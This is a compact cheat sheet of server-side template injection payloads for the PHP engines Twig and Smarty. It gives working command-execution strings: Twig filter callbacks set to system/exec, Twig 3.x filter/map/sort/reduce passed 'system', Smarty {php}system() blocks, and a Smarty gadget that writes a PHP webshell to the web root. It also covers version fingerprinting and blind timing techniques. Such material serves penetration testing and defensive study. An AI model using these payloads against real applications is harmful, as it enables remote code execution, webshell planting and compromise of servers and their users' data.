# SSTI — PHP engines (Twig, Smarty)

## Twig

**Mechanism** — Twig is sandboxed, but `_self` exposes the environment, and the built-in
`filter`/`map`/`sort`/`reduce` filters accept a **PHP callable name** as their argument — passing
`system`/`exec` turns a data filter into command execution. Twig 1.x/2.x can also *register* an
undefined-filter callback.
```
{{7*7}}                                   # 49 ; {{7*'7'}} → 49 (vs Jinja 7777777) distinguishes Twig
# Twig 1.x / 2.x:
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}
# Twig 3.x (registerUndefinedFilterCallback removed) — callable via a built-in filter:
{{ ['id']|filter('system') }}
{{ ['id', 0]|reduce('system') }}
{{ ['id']|map('system')|join }}
{{ ['id']|sort('system')|first }}
```

## Smarty

**Mechanism** — Smarty can embed PHP; `{php}` runs it directly (pre-3.1 / when `$php_handling`
permits), and post-3.1 static-method/`self` gadgets reach a PHP callable or write a webshell.
```
{php}system('id');{/php}                  # pre-3.1
{system('id')}                            # very old
# static-method write-a-shell gadget (version-specific):
{Smarty_Internal_Write_File::writeFile("/var/www/html/x.php","<?php system($_GET['c']); ?>",self::clearConfig())}
{$smarty.version}                         # fingerprint the version first — gadget availability is version-gated
```

**Blind oracle** — Twig `{{ ['id']|filter('system') }}` with output suppressed → swap to
`|filter('phpinfo')` (renders regardless) or a `sleep`-based callable for timing; PHP `sleep(5)` in
Smarty for timing.
